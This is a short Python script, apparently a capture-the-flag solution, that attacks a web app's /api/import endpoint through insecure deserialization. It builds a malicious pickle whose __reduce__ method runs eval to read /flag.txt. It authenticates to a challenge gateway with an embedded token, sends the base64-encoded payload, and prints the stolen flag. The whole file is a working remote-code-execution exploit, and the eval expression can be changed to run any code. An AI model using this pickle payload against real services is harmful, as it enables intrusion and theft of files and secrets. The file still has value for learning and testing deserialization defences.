import base64
import json
import pickle

import requests

GATEWAY = "gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=eyJleHAiOjE3NzU4Nzc5MjgsInJvdXRlIjoidGVhbS0xMC0xNy1wcm9maWxlLXZhdWx0LTE3NzU4NzYxMjAifQ.6Bwg3h-0QpW7ovnpEXw-g8J3WWkdWy_0vcIvPkSjZl0"


class Exploit:
    def __reduce__(self):
        expr = (
            '{"flag": __import__("pathlib").Path("/flag.txt").read_text(), '
            '"theme": "light", "language": "en", "timezone": "UTC"}'
        )
        return (eval, (expr,))


def build_blob():
    payload = pickle.dumps(Exploit(), protocol=4)
    return base64.b64encode(payload).decode()


def main():
    host, token = GATEWAY.split("?", 1)
    base_url = f"http://{host}"

    session = requests.Session()
    session.trust_env = False

    # Prime the session so the gateway sets FCTF_Auth_Token for the routed app.
    bootstrap = session.get(f"{base_url}/?{token}", allow_redirects=False, timeout=10)
    if bootstrap.status_code != 302:
        raise SystemExit(
            f"Gateway bootstrap failed: HTTP {bootstrap.status_code}\n{bootstrap.text}"
        )

    response = session.post(
        f"{base_url}/api/import",
        json={"blob": build_blob()},
        timeout=10,
    )
    if not response.ok:
        raise SystemExit(f"Request failed: HTTP {response.status_code}\n{response.text}")

    result = response.json()

    flag = result.get("profile", {}).get("flag")
    if not flag:
        raise SystemExit(f"Exploit ran but no flag was returned:\n{json.dumps(result, indent=2)}")

    print(flag.strip())


if __name__ == "__main__":
    main()
